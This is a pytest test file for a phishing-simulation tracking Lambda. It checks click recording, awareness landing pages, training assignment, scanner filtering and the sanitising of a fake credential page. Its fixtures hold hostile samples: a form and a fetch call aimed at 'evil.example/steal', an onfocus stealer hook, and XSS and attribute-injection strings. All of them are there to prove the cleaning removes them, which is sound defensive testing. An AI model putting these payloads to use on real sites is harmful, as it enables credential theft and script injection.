"""tracking: a click is recorded, then the campaign's landing page is shown.
Every table is a stand-in; nothing here calls AWS."""
import importlib.util
import json
import os
from pathlib import Path
from types import SimpleNamespace

import pytest
from botocore.exceptions import ClientError

MODULE_PATH = Path(__file__).resolve().parents[1] / "tracking" / "lambda_function.py"


@pytest.fixture(scope="module")
def mod():
    os.environ.setdefault("AWS_DEFAULT_REGION", "ap-south-1")
    os.environ.setdefault("RECIPIENTS_TABLE", "proj-recipients")
    os.environ.setdefault("EVENTS_TABLE", "proj-events")
    os.environ.setdefault("TRACKING_TOKEN_INDEX", "trackingToken-index")
    spec = importlib.util.spec_from_file_location("tracking", MODULE_PATH)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


class _Table:
    def __init__(self, rows=None, key=None, fail=False):
        self.rows, self.key, self.fail = rows or {}, key, fail
        self.puts, self.updates = [], []

    def get_item(self, Key):
        if self.fail:
            raise ClientError({"Error": {"Code": "AccessDeniedException", "Message": "no"}}, "GetItem")
        return {"Item": self.rows[Key[self.key]]} if Key[self.key] in self.rows else {}

    def query(self, **kw):
        return {"Items": list(self.rows.values())}

    def put_item(self, Item, **kw):
        self.puts.append(Item)

    def update_item(self, **kw):
        self.updates.append(kw)


LP = '<div style="background:#0d58be"><h1>Oops! You have been phished</h1></div>'
# pressing the lure page's "View document" button (opening the link records nothing)
OPEN = {"routeKey": "POST /track/{trackingToken}/open", "requestContext": {"http": {"method": "POST"}}}


def _click(mod, monkeypatch, campaign, pages=None, fail=False):
    monkeypatch.setattr(mod, "recipients_table", _Table({"r": {"campaignId": "CMP-1", "recipientId": "R-1"}}))
    events = _Table()
    monkeypatch.setattr(mod, "events_table", events)
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": campaign} if campaign else {}, "campaignId", fail))
    monkeypatch.setattr(mod, "landing_pages_table", _Table(pages or {}, "LandingPageID"))
    resp = mod.lambda_handler({"pathParameters": {"trackingToken": "tok"}, **OPEN}, SimpleNamespace(aws_request_id="t"))
    return resp, events


def test_tables_default_next_to_the_recipients_table(mod):
    prefix = mod.RECIPIENTS_TABLE.rsplit("-", 1)[0]
    assert mod.CAMPAIGNS_TABLE == f"{prefix}-campaigns"
    assert mod.LANDING_PAGES_TABLE == f"{prefix}-landing-pages"
    assert mod._sibling_table("x") == f"{prefix}-x"


def test_the_chosen_catalogue_page_is_shown_after_the_click_is_recorded(mod, monkeypatch):
    resp, events = _click(mod, monkeypatch, {"campaignId": "CMP-1", "landingPageId": "LP-001"}, {"LP-001": {"LandingPageContent": LP}})
    assert resp["statusCode"] == 200
    assert "Oops! You have been phished" in resp["body"] and resp["body"].startswith("<!DOCTYPE html>")
    assert events.puts[0]["eventType"] == "CLICK"


def test_the_campaigns_own_edited_page_wins(mod, monkeypatch):
    own = "<p>Custom page for this campaign</p>"
    resp, _ = _click(mod, monkeypatch, {"landingPageId": "LP-001", "landingPageContent": own}, {"LP-001": {"LandingPageContent": LP}})
    assert own in resp["body"] and "Oops" not in resp["body"]


@pytest.mark.parametrize(
    "campaign, pages",
    [
        ({"landingPageId": "LP-404"}, {}),  # page deleted
        ({"landingPageId": ""}, {}),  # none chosen
        ({"landingPageId": "LP-001"}, {"LP-001": {"LandingPageContent": "   "}}),
        (None, {}),  # campaign gone
    ],
)
def test_no_page_means_the_standard_awareness_page(mod, monkeypatch, campaign, pages):
    resp, events = _click(mod, monkeypatch, campaign, pages)
    assert resp["statusCode"] == 200 and "Security Awareness Training" in resp["body"]
    assert events.puts  # still recorded


def test_unreadable_tables_still_record_and_show_the_standard_page(mod, monkeypatch):
    resp, events = _click(mod, monkeypatch, {"landingPageId": "LP-001"}, fail=True)
    assert resp["statusCode"] == 200 and "Security Awareness Training" in resp["body"]
    assert events.puts


def test_the_page_can_run_no_script_and_submit_no_form(mod, monkeypatch):
    resp, _ = _click(mod, monkeypatch, {"landingPageId": "LP-001"}, {"LP-001": {"LandingPageContent": LP}})
    csp = resp["headers"]["Content-Security-Policy"]
    assert "default-src 'none'" in csp and "script-src" not in csp
    assert "form-action 'none'" in csp


def test_a_bad_token_is_404_and_reads_no_page(mod, monkeypatch):
    monkeypatch.setattr(mod, "recipients_table", _Table({}))
    monkeypatch.setattr(mod, "campaigns_table", _Table({}, "campaignId", fail=True))
    resp = mod.lambda_handler({"pathParameters": {"trackingToken": "nope"}}, SimpleNamespace(aws_request_id="t"))
    assert resp["statusCode"] == 404
    json.dumps(resp)  # serialisable


# --- a click assigns the campaign's training path ---------------------------

class _Assignments:
    def __init__(self, rows=None, fail=None):
        self.rows, self.fail, self.puts = list(rows or []), fail, []

    def query(self, **kw):
        if self.fail:
            raise ClientError({"Error": {"Code": self.fail, "Message": "no"}}, "Query")
        return {"Items": self.rows}

    def put_item(self, Item, ConditionExpression=None):
        self.puts.append(Item)


class _Users:
    def query(self, **kw):
        return {"Items": [{"UserEMailID": "ana@x.example", "Department": "AIDA", "Country": "Spain"}]}


def _assign(mod, monkeypatch, campaign, mine=(), fail=None, recipient=None):
    recipients = _Table()
    assignments = _Assignments(mine, fail)
    monkeypatch.setattr(mod, "recipients_table", recipients)
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": campaign}, "campaignId"))
    monkeypatch.setattr(mod, "assignments_table", assignments)
    monkeypatch.setattr(mod, "users_table", _Users())
    who = recipient or {"campaignId": "CMP-1", "recipientId": "R-1", "recipientEmail": "Ana@X.example"}
    out = mod.assign_training("CMP-1", who, "2026-11-10T09:00:00Z")
    return out, assignments, recipients


def test_a_click_assigns_the_campaigns_path_once(mod, monkeypatch):
    out, assignments, recipients = _assign(mod, monkeypatch, {"trainingId": "TP-00001"})
    assert out == "A#2026-11-10T09:00:00Z#TP-00001"
    (row,) = assignments.puts
    assert (row["owner"], row["source"], row["campaignId"], row["recipientId"]) == ("ana@x.example", "ASSIGNED", "CMP-1", "R-1")
    assert (row["department"], row["country"], row["status"]) == ("AIDA", "Spain", "ASSIGNED")
    assert row["dueAt"] == "2026-11-24T09:00:00Z"
    assert recipients.updates[0]["ExpressionAttributeValues"] == {":a": out}


def test_no_assignment_when_there_is_nothing_to_assign(mod, monkeypatch):
    # no path, a test campaign, the path already open, or the click already led to training
    assert _assign(mod, monkeypatch, {})[0] is None
    assert _assign(mod, monkeypatch, {"trainingId": "TP-1", "isTestCampaign": True})[0] is None
    out, assignments, _ = _assign(mod, monkeypatch, {"trainingId": "TP-1"}, mine=[{"TrainingPathID": "TP-1"}])
    assert out is None and assignments.puts == []
    already = {"campaignId": "CMP-1", "recipientId": "R-1", "recipientEmail": "a@x", "trainingAssignmentId": "A#1"}
    assert _assign(mod, monkeypatch, {"trainingId": "TP-1"}, recipient=already)[0] is None
    # a path passed before is assigned again
    assert _assign(mod, monkeypatch, {"trainingId": "TP-1"}, mine=[{"TrainingPathID": "TP-1", "quizPassed": True}])[0]


def test_an_assignment_failure_never_loses_the_click(mod, monkeypatch, capsys):
    out, _, _ = _assign(mod, monkeypatch, {"trainingId": "TP-1"}, fail="AccessDeniedException")
    assert out is None
    assert "Training not assigned" in capsys.readouterr().out


def test_dynamic_fields_are_filled_from_the_recipient_and_escaped(mod):
    page = "<p>Hi @UserName ({{email}}) from @UserDepartment, @UserCountry. @ManagerName|{{employeeId}}|</p>"
    out = mod.personalize_landing(page, {
        "recipientName": "<b>Asha</b>", "recipientEmail": "a@x.com",
        "department": "Ops", "country": "IN",
    })
    assert "Hi &lt;b&gt;Asha&lt;/b&gt; (a@x.com) from Ops, IN." in out
    assert "@" not in out.replace("a@x.com", "") and "{{" not in out


def test_the_served_page_is_personalised(mod, monkeypatch):
    page = {"LandingPageContent": "<h1>Oops @UserName</h1>"}
    monkeypatch.setattr(mod, "recipients_table", _Table({"r": {"campaignId": "CMP-1", "recipientId": "R-1", "recipientName": "Ravi"}}))
    monkeypatch.setattr(mod, "events_table", _Table())
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": {"landingPageId": "LP-001"}}, "campaignId"))
    monkeypatch.setattr(mod, "landing_pages_table", _Table({"LP-001": page}, "LandingPageID"))
    resp = mod.lambda_handler({"pathParameters": {"trackingToken": "tok"}, **OPEN}, SimpleNamespace(aws_request_id="t"))
    assert "<h1>Oops Ravi</h1>" in resp["body"]


# --- the browser page (stage 2) and the compromise --------------------------

BROWSER = (
    '<div class="vshield-canvas-item" data-type="card">'
    '<h3>Sign in to @UserName</h3>'
    '<input type="text" name="user" value="{{email}}">'
    '<input type="password" name="pass" form="elsewhere" onfocus="steal()">'
    '<form action="https://evil.example/steal" method="post"><textarea name="otp"></textarea></form>'
    '<script>fetch("https://evil.example")</script>'
    '<div class="vshield-canvas-item" data-action="training">'
    '<a href="{{compromiseLink}}" onclick="return false;" style="display:block;background:#0078D4;color:#fff">Sign in</a>'
    '</div></div>'
)


def _track(mod, monkeypatch, campaign, event_extra=None, pages=None):
    recipients = _Table({"r": {"campaignId": "CMP-1", "recipientId": "R-1", "recipientEmail": "ana@x.example"}})
    events = _Table()
    monkeypatch.setattr(mod, "recipients_table", recipients)
    monkeypatch.setattr(mod, "events_table", events)
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": campaign}, "campaignId"))
    monkeypatch.setattr(mod, "landing_pages_table", _Table(pages or {}, "LandingPageID"))
    event = {"pathParameters": {"trackingToken": "tok"}, **OPEN, **(event_extra or {})}
    return mod.lambda_handler(event, SimpleNamespace(aws_request_id="t")), events, recipients


BROWSER_LINK = {"queryStringParameters": {"next": "browser"}}
COMPROMISE = {
    "routeKey": "POST /track/{trackingToken}/compromise",
    "requestContext": {"http": {"method": "POST"}},
    "body": "user=ana%40x.example&pass=hunter2",
}


def test_the_browser_link_records_a_click_and_shows_the_browser_page(mod, monkeypatch):
    resp, events, recipients = _track(mod, monkeypatch, {"browserPageHtml": BROWSER, "landingPageId": "LP-001"}, BROWSER_LINK)
    body = resp["body"]
    assert resp["statusCode"] == 200 and "Sign in to " in body
    assert events.puts[0]["eventType"] == "CLICK" and events.puts[0]["stage"] == "BROWSER_PAGE"
    assert "clickedAt" in recipients.updates[0]["UpdateExpression"]
    assert '<form method="post" action="tok/compromise"' in body
    assert "form-action 'self'" in resp["headers"]["Content-Security-Policy"]
    assert 'value="ana@x.example"' in body  # personalised


def test_the_browser_page_can_send_nothing_typed(mod, monkeypatch):
    body = _track(mod, monkeypatch, {"browserPageHtml": BROWSER}, BROWSER_LINK)[0]["body"]
    body = body[body.index("<body>"):]
    assert "name=" not in body and 'form="' not in body
    assert "<script" not in body and "evil.example" not in body
    assert "onclick" not in body and "onfocus" not in body
    assert body.count("<form") == 1  # only the page's own
    # the link became a submit button that keeps its look
    assert '<button type="submit" class="vshield-canvas-item"' not in body
    assert '<button type="submit" style="border:none;' in body and "background:#0078D4" in body
    assert "<a " not in body
    assert "width:100%;display:block" in body  # a block link still fills its row
    assert "contenteditable" not in _track(mod, monkeypatch, {"browserPageHtml": '<p contenteditable="true" style="cursor: move">Hi</p>'}, BROWSER_LINK)[0]["body"]


def test_a_field_name_cannot_slip_past_the_cleaning(mod):
    """Any separator before `name` (a slash, a tab, a newline, upper case) is
    still removed, and a value that merely contains "/name=" is left alone."""
    clean = mod.browser_page_content
    for tag in (
        '<input type="text"/name="pw">',
        '<input\tname="pw">',
        "<input\nNAME='pw'>",
        '<INPUT type=password/ name=pw>',
        '<button/formaction="https://evil.example">Go</button>',
        '<textarea form="f" name="x"></textarea>',
        '<select/name=x></select>',
    ):
        out = clean(tag)
        assert "name=" not in out.lower() and "formaction" not in out.lower() and "form=" not in out.lower(), (tag, out)
    assert 'data-x="http://a/name=1"' in clean('<input data-x="http://a/name=1" name="n">')
    assert clean('<input type="password" name="pw">') == '<input type="password">'


def test_no_browser_page_means_the_landing_page(mod, monkeypatch):
    resp, events, _ = _track(mod, monkeypatch, {"landingPageId": "LP-001"}, BROWSER_LINK, {"LP-001": {"LandingPageContent": LP}})
    assert "Oops! You have been phished" in resp["body"]
    assert "form-action 'none'" in resp["headers"]["Content-Security-Policy"]
    assert events.puts[0]["eventType"] == "CLICK"


def test_a_plain_link_still_shows_the_landing_page_when_a_browser_page_exists(mod, monkeypatch):
    resp, events, _ = _track(mod, monkeypatch, {"browserPageHtml": BROWSER, "landingPageId": "LP-001"}, None, {"LP-001": {"LandingPageContent": LP}})
    assert "Oops! You have been phished" in resp["body"] and events.puts[0]["stage"] == "LANDING_PAGE"


def test_submitting_the_browser_page_marks_compromised_and_shows_the_landing_page(mod, monkeypatch, capsys):
    resp, events, recipients = _track(mod, monkeypatch, {"browserPageHtml": BROWSER, "landingPageId": "LP-001"}, COMPROMISE, {"LP-001": {"LandingPageContent": LP}})
    assert resp["statusCode"] == 200 and "Oops! You have been phished" in resp["body"]
    (event,) = events.puts
    assert event["eventType"] == "COMPROMISE" and event["eventSource"] == "BROWSER_PAGE"
    update = recipients.updates[0]
    assert "compromisedAt = if_not_exists(compromisedAt" in update["UpdateExpression"]
    assert "clickedAt = if_not_exists(clickedAt" in update["UpdateExpression"]
    # nothing that was typed is stored or logged
    stored = json.dumps([events.puts, recipients.updates], default=list) + capsys.readouterr().out
    assert "hunter2" not in stored and "ana%40" not in stored


def test_a_compromise_with_a_bad_token_is_404(mod, monkeypatch):
    monkeypatch.setattr(mod, "recipients_table", _Table({}))
    events = _Table()
    monkeypatch.setattr(mod, "events_table", events)
    resp = mod.lambda_handler({"pathParameters": {"trackingToken": "nope"}, **COMPROMISE}, SimpleNamespace(aws_request_id="t"))
    assert resp["statusCode"] == 404 and events.puts == []


def test_the_landing_pages_training_link_leaves_the_api_domain(mod, monkeypatch):
    page = {"LandingPageContent": '<a href="/my-training" target="_top">Start training</a>'}
    campaign = {"landingPageId": "LP-001", "appBaseUrl": "https://app.example.com/"}
    resp, _, _ = _track(mod, monkeypatch, campaign, None, {"LP-001": page})
    assert 'href="https://app.example.com/my-training"' in resp["body"]


def test_the_canvas_editors_my_training_on_click_goes_to_the_app(mod, monkeypatch):
    page = {"LandingPageContent": '<a href="{{trainingLink}}" data-action="my-training">Go to My Training</a>'}
    campaign = {"landingPageId": "LP-001", "appBaseUrl": "https://app.example.com/"}
    resp, _, _ = _track(mod, monkeypatch, campaign, None, {"LP-001": page})
    assert 'href="https://app.example.com/my-training"' in resp["body"]
    assert "{{trainingLink}}" not in resp["body"]


def test_the_standard_page_links_training_only_to_a_plain_origin(mod, monkeypatch):
    resp, _, _ = _track(mod, monkeypatch, {"appBaseUrl": "https://app.example.com"})
    assert 'href="https://app.example.com/my-training"' in resp["body"]
    for bad in ("javascript:alert(1)", "https://x.example/path", "https://x.example\" onmouseover=\"y"):
        resp, _, _ = _track(mod, monkeypatch, {"appBaseUrl": bad})
        assert "<a class=\"training-button\"" not in resp["body"]
        assert "Your security training has been assigned" in resp["body"]


def test_app_base_url_env_wins(mod, monkeypatch):
    monkeypatch.setattr(mod, "APP_BASE_URL", "https://vshield.example.com")
    assert mod.training_url({"appBaseUrl": "http://localhost:5173"}) == "https://vshield.example.com/my-training"
    monkeypatch.setattr(mod, "APP_BASE_URL", "")
    assert mod.training_url({"appBaseUrl": "http://localhost:5173"}) == "http://localhost:5173/my-training"
    assert mod.training_url(None) is None


# --- phase 2a: opening the link records nothing; the lure page's button does ---

def _open_link(mod, monkeypatch, campaign, extra=None):
    recipients, events = _Table({"r": {"campaignId": "CMP-1", "recipientId": "R-1", "recipientEmail": "ana@x.example"}}), _Table()
    assignments = _Assignments()
    monkeypatch.setattr(mod, "users_table", _Users())
    monkeypatch.setattr(mod, "recipients_table", recipients)
    monkeypatch.setattr(mod, "events_table", events)
    monkeypatch.setattr(mod, "assignments_table", assignments)
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": campaign}, "campaignId"))
    monkeypatch.setattr(mod, "landing_pages_table", _Table({}, "LandingPageID"))
    resp = mod.lambda_handler({"pathParameters": {"trackingToken": "tok"}, **(extra or {})}, SimpleNamespace(aws_request_id="t"))
    return resp, events, recipients, assignments


def test_opening_the_link_shows_the_lure_page_and_records_nothing(mod, monkeypatch):
    camp = {"emailSubject": "Q4 bonus letter", "senderName": "HR Team", "trainingId": "TP-00001"}
    resp, events, recipients, assignments = _open_link(mod, monkeypatch, camp)
    body = resp["body"]
    assert resp["statusCode"] == 200 and "Q4 bonus letter" in body and "HR Team shared a document" in body
    assert '<form method="post" action="tok/open"><button type="submit">View document</button>' in body
    assert "form-action 'self'" in resp["headers"]["Content-Security-Policy"]
    assert "script-src" not in resp["headers"]["Content-Security-Policy"] and "<script" not in body
    assert events.puts == [] and recipients.updates == [] and assignments.puts == []  # not phished, no training
    # the browser-page link carries on through the button
    resp = _open_link(mod, monkeypatch, camp, BROWSER_LINK)[0]
    assert 'action="tok/open?next=browser"' in resp["body"]


def test_the_lure_page_escapes_what_the_campaign_says(mod, monkeypatch):
    body = _open_link(mod, monkeypatch, {"lureDocumentName": '<img src=x onerror=alert(1)>.pdf', "senderName": "A&B"})[0]["body"]
    assert "<img src=x" not in body and "&lt;img src=x onerror=alert(1)&gt;.pdf" in body and "A&amp;B shared" in body


def test_pressing_the_button_marks_phished_assigns_training_and_shows_the_awareness_page(mod, monkeypatch):
    resp, events, recipients, assignments = _open_link(
        mod, monkeypatch, {"trainingId": "TP-00001"}, {**OPEN, "headers": {"user-agent": "Mozilla/5.0 (Windows NT 10.0) Edg/120"}})
    assert resp["statusCode"] == 200 and "form-action 'none'" in resp["headers"]["Content-Security-Policy"]
    (event,) = events.puts
    assert event["eventType"] == "CLICK" and event["eventSource"] == "LURE_PAGE_BUTTON" and event["userAgent"].startswith("Mozilla/5.0")
    assert "clickedAt" in recipients.updates[0]["UpdateExpression"]
    assert assignments.puts and assignments.puts[0]["TrainingPathID"] == "TP-00001"


def test_a_known_scanner_pressing_the_button_is_not_counted(mod, monkeypatch, capsys):
    resp, events, recipients, assignments = _open_link(
        mod, monkeypatch, {"trainingId": "TP-00001"}, {**OPEN, "headers": {"user-agent": "Mozilla/5.0 (compatible; BingPreview/1.0b)"}})
    assert resp["statusCode"] == 200
    assert events.puts == [] and recipients.updates == [] and assignments.puts == []
    assert "Scanner press not counted" in capsys.readouterr().out


def test_the_scanner_list_is_a_setting(mod, monkeypatch):
    monkeypatch.setattr(mod, "SCANNER_USER_AGENTS", ("acme-scanner",))
    assert mod.is_scanner({"headers": {"user-agent": "ACME-Scanner/2.0"}})
    assert not mod.is_scanner({"headers": {"user-agent": "Mozilla/5.0 (compatible; BingPreview/1.0b)"}})
    assert not mod.is_scanner({"headers": {}})


class _ClaimingRecipients:
    """A recipient row whose trainingAssignmentId honours the claim's condition."""

    def __init__(self):
        self.row, self.updates = {}, []

    def update_item(self, **kw):
        self.updates.append(kw)
        new = kw["ExpressionAttributeValues"][":a"]
        if kw["UpdateExpression"].startswith("REMOVE"):
            if self.row.get("trainingAssignmentId") == new:
                self.row.pop("trainingAssignmentId")
            return
        if self.row.get("trainingAssignmentId") not in (None, new):
            raise ClientError({"Error": {"Code": "ConditionalCheckFailedException", "Message": "no"}}, "UpdateItem")
        self.row["trainingAssignmentId"] = new


def _race(mod, monkeypatch, put_fails=False):
    recipients, assignments = _ClaimingRecipients(), _Assignments()  # its query finds nothing, as both presses read first
    if put_fails:
        def refuse(Item, ConditionExpression=None):
            raise ClientError({"Error": {"Code": "ProvisionedThroughputExceededException", "Message": "no"}}, "PutItem")
        assignments.put_item = refuse
    monkeypatch.setattr(mod, "recipients_table", recipients)
    monkeypatch.setattr(mod, "campaigns_table", _Table({"CMP-1": {"trainingId": "TP-1"}}, "campaignId"))
    monkeypatch.setattr(mod, "assignments_table", assignments)
    monkeypatch.setattr(mod, "users_table", _Users())
    who = {"campaignId": "CMP-1", "recipientId": "R-1", "recipientEmail": "ana@x.example"}
    return recipients, assignments, who


def test_two_presses_at_once_assign_the_training_once(mod, monkeypatch):
    # Both presses found no assignment (they read at the same moment); only the
    # one that claims the person's row writes one.
    recipients, assignments, who = _race(mod, monkeypatch)
    first = mod.assign_training("CMP-1", who, "2026-11-10T09:00:00Z")
    second = mod.assign_training("CMP-1", who, "2026-11-10T09:00:01Z")
    assert first == "A#2026-11-10T09:00:00Z#TP-1" and second is None
    assert [a["assignmentId"] for a in assignments.puts] == [first]
    assert recipients.row["trainingAssignmentId"] == first


def test_a_redelivered_press_finishes_its_own_assignment(mod, monkeypatch):
    recipients, assignments, who = _race(mod, monkeypatch)
    recipients.row["trainingAssignmentId"] = "A#2026-11-10T09:00:00Z#TP-1"  # claimed, then the worker died
    assert mod.assign_training("CMP-1", who, "2026-11-10T09:00:00Z") == "A#2026-11-10T09:00:00Z#TP-1"
    assert len(assignments.puts) == 1


def test_a_claim_whose_assignment_failed_is_released(mod, monkeypatch, capsys):
    recipients, _, who = _race(mod, monkeypatch, put_fails=True)
    assert mod.assign_training("CMP-1", who, "2026-11-10T09:00:00Z") is None
    assert "trainingAssignmentId" not in recipients.row  # a later press can assign it
    assert "Training not assigned" in capsys.readouterr().out
